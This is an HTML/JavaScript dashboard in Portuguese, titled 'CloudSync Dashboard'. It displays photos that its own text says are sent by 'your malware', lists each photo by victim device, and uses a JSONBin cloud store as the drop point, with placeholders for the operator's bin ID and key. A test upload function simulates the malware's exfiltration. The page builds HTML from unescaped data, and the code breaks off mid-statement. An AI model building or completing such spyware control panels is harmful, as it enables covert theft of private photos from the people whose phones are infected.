<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CloudSync Dashboard</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #f4f6f8; margin: 0; padding: 20px; }
        .header { background: #fff; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); margin-bottom: 20px; display: flex; justify-content: space-between; align-items: center; }
        .header h1 { margin: 0; color: #333; font-size: 24px; }
        .status { color: #28a745; font-weight: bold; font-size: 14px; }
        .grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(200px, 1fr)); gap: 20px; }
        .card { background: white; border-radius: 8px; overflow: hidden; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
        .card img { width: 100%; height: 150px; object-fit: cover; cursor: pointer; }
        .card-info { padding: 10px; }
        .card-info p { margin: 5px 0; font-size: 12px; color: #666; }
        .device-id { font-weight: bold; color: #007bff; }
        #loading { text-align: center; padding: 20px; color: #666; }
        .error { color: red; text-align: center; margin-top: 20px; }
        .btn { padding: 10px 20px; background: #007bff; color: white; border: none; border-radius: 4px; cursor: pointer; }
        .btn:hover { background: #0056b3; }
        #upload-section { background: #fff; padding: 20px; border-radius: 8px; margin-bottom: 20px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
    </style>
</head>
<body>

    <div class="header">
        <h1>CloudSync Dashboard</h1>
        <span class="status">● Online</span>
    </div>

    <!-- Seção de Upload Simples (Para testar sem o celular) -->
    <div id="upload-section">
        <h3>Enviar Foto de Teste</h3>
        <input type="file" id="photoInput" accept="image/jpeg" />
        <button class="btn" onclick="uploadTestPhoto()">Enviar para Servidor</button>
        <p><small>Isso simula o envio do seu malware.</small></p>
    </div>

    <div id="loading">Carregando fotos...</div>
    <div id="error-msg" class="error"></div>
    <div class="grid" id="photo-grid"></div>

    <script>
        // CONFIGURAÇÃO: Substitua pelo seu JSONBin ID e Key se quiser salvar na nuvem
        // Se não tiver, as fotos ficam no localStorage do navegador atual.
        const USE_JSONBIN = true; // Mude para false para teste local rápido
        const JSONBIN_URL = "https://api.jsonbin.io/v3/b/SEU_BIN_ID_AQUI"; // COLE SEU BIN ID AQUI
        const JSONBIN_KEY = "SEU_API_KEY_AQUI"; // COLE SUA API KEY AQUI

        // Função para carregar as fotos
        function loadPhotos() {
            const grid = document.getElementById('photo-grid');
            const loading = document.getElementById('loading');
            const error = document.getElementById('error-msg');
            
            grid.innerHTML = '';

            if (USE_JSONBIN && JSONBIN_URL.includes("SEU_BIN_ID")) {
                loading.textContent = "Configure o JSONBin no código ou use o modo LocalStorage.";
                return;
            }

            if (USE_JSONBIN) {
                // Busca do JSONBin
                fetch(JSONBIN_URL, {
                    headers: { "X-Master-Key": JSONBIN_KEY }
                })
                .then(res => res.json())
                .then(data => {
                    const photos = data.record;
                    displayPhotos(photos);
                })
                .catch(err => {
                    loading.textContent = "Erro ao carregar do JSONBin.";
                    console.error(err);
                });
            } else {
                // Busca do LocalStorage (Modo Simples)
                const photos = JSON.parse(localStorage.getItem('malware_photos') || '[]');
                displayPhotos(photos);
            }
        }

        function displayPhotos(photos) {
            const grid = document.getElementById('photo-grid');
            const loading = document.getElementById('loading');
            
            grid.innerHTML = '';
            
            if (!Array.isArray(photos) || photos.length === 0) {
                loading.textContent = 'Nenhuma foto encontrada.';
                return;
            }

            loading.style.display = 'none';
            
            // Mostra as mais recentes primeiro
            photos.reverse().forEach(photo => {
                const card = document.createElement('div');
                card.className = 'card';
                card.innerHTML = `
                    <img src="${photo.url}" alt="Foto" onclick="window.open('${photo.url}', '_blank')">
                    <div class="card-info">
                        <p class="device-id">Dispositivo: ${photo.deviceId}</p>
                        <p>Data: ${new Date(photo.timestamp).toLocaleString()}</p>
                    </div>
                `;
                grid.appendChild(card);
            });
        }

        // Função para enviar foto (Simulação do Malware)
        function uploadTestPhoto() {
            const fileInput = document.getElementById('photoInput');
            if (fileInput.files.length === 0) {
                alert("Selecione uma foto!");
                return;
            }

            const file = fileInput.files[0];
            const reader = new FileReader();
            
            reader.onloadend = function() {
                const base64 = reader.result;
                
                const newPhoto = {
                    deviceId: "Teste_Painel_Web",
                    url: base64,
                    timestamp: Date.now()
                };

                if (USE_JSONBIN && !JSONBIN_URL.includes("SEU_BIN_ID")) {
                    // Envia para o JSONBin
                    fetch(JSONBIN_URL, {
                        method: "PUT",
                        headers: {
                            "Content-Type": "application/json",
                            "X-Master-Key": JSONBIN_KEY
                        },
                        body: JSON.stringify([...(JSON.parse(localStorage.getItem('malware_photos') || '[]').reverse() || []), newPhoto].reverse())
